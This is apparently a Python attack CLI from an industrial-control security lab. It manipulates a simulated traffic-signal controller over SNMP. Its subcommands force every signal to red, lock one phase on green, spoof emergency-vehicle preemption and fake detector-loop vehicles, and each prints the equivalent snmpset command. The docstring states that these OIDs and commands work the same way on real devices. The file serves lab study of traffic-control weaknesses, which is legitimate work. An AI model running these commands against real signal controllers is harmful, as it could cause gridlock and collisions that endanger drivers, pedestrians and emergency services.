"""Attack CLI.

Each subcommand boils down to a single ``snmpset`` on the lab controller.
With a real device, the same operations are reachable with Net-SNMP's
``snmpset`` binary using identical OIDs.

Usage:
    python attack.py recon
    python attack.py eternal-red
    python attack.py reset
    python attack.py green-forever --phase 1
    python attack.py preemption --phase 2
    python attack.py loop-spoof --mask 10
    python attack.py screenshot --name eternal_red.png
"""
import argparse
import os
import sys
import time

sys.path.insert(0, os.path.dirname(__file__))

from snmp_client import OIDS, set_sync


def cmd_recon(args):
    from recon import main as recon_main
    recon_main()


def cmd_eternal_red(args):
    print("[*] attack: ETERNAL RED (gridlock)")
    print(f"    snmpset -v2c -c private 127.0.0.1:1161 {OIDS['forceAllRed']} i 1")
    set_sync(OIDS["forceAllRed"], 1)
    print("[+] forceAllRed = 1 -> all directions red")


def cmd_green_forever(args):
    p = args.phase
    print(f"[*] attack: GREEN FOREVER (phase {p})")
    print(f"    snmpset -v2c -c private 127.0.0.1:1161 {OIDS['greenLockPhase']} i {p}")
    set_sync(OIDS["greenLockPhase"], p)
    print(f"[+] greenLockPhase = {p} -> {'NS' if p==1 else 'EW'} green locked")


def cmd_preemption(args):
    p = args.phase
    print(f"[*] attack: PREEMPTION SPAM (fake ambulance, phase {p})")
    print(f"    snmpset -v2c -c private 127.0.0.1:1161 {OIDS['preemptionPhase']} i {p}")
    set_sync(OIDS["preemptionPhase"], p)
    print(f"[+] preemptionPhase = {p} -> phase override")


def cmd_loop_spoof(args):
    m = args.mask
    print(f"[*] attack: LOOP SPOOF (mask=0b{m:04b})")
    print(f"    snmpset -v2c -c private 127.0.0.1:1161 {OIDS['loopSpoofMask']} i {m}")
    set_sync(OIDS["loopSpoofMask"], m)
    bits = [name for bit, name in enumerate("NESW") if m & (1 << bit)]
    print(f"[+] loopSpoofMask = {m} -> spoofed vehicles on: {','.join(bits) or '(none)'}")


def cmd_reset(args):
    print("[*] reset: clearing all attack flags")
    for k in ("forceAllRed", "greenLockPhase", "preemptionPhase", "loopSpoofMask"):
        set_sync(OIDS[k], 0)
    print("[+] controller back to normal cycle")


def cmd_screenshot(args):
    print(f"[*] screenshot trigger: {args.name}")
    set_sync(OIDS["screenshotRequest"], args.name)
    print(f"[+] TraCI will save it on the next step -> captures/{args.name}")


def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="cmd", required=True)

    sub.add_parser("recon")
    sub.add_parser("eternal-red")
    sub.add_parser("reset")
    p_gf = sub.add_parser("green-forever")
    p_gf.add_argument("--phase", type=int, choices=[1, 2], required=True)
    p_pr = sub.add_parser("preemption")
    p_pr.add_argument("--phase", type=int, choices=[1, 2], required=True)
    p_ls = sub.add_parser("loop-spoof")
    p_ls.add_argument("--mask", type=int, required=True,
                      help="4-bit mask, N=1 E=2 S=4 W=8")
    p_ss = sub.add_parser("screenshot")
    p_ss.add_argument("--name", default=f"shot_{int(time.time())}.png")

    args = ap.parse_args()
    handlers = {
        "recon": cmd_recon,
        "eternal-red": cmd_eternal_red,
        "reset": cmd_reset,
        "green-forever": cmd_green_forever,
        "preemption": cmd_preemption,
        "loop-spoof": cmd_loop_spoof,
        "screenshot": cmd_screenshot,
    }
    handlers[args.cmd](args)


if __name__ == "__main__":
    main()
